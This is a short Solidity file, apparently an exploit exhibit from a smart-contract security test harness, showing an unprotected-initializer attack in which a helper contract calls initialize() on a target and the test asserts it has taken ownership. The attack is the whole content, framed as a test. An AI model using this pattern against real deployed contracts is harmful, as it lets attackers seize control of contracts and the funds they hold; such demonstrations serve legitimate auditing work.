// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IInitializable_230_L13_r1 {
    function initialize() external;
}

contract InitAttacker_230_L13_r1 {
    constructor(address target) {
        IInitializable_230_L13_r1(target).initialize();
    }
}

contract Exploit_230_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(new InitAttacker_230_L13_r1(address(blueprint)));

        assertEq(blueprint.owner(), attacker, "attacker did not take ownership");
    }
}
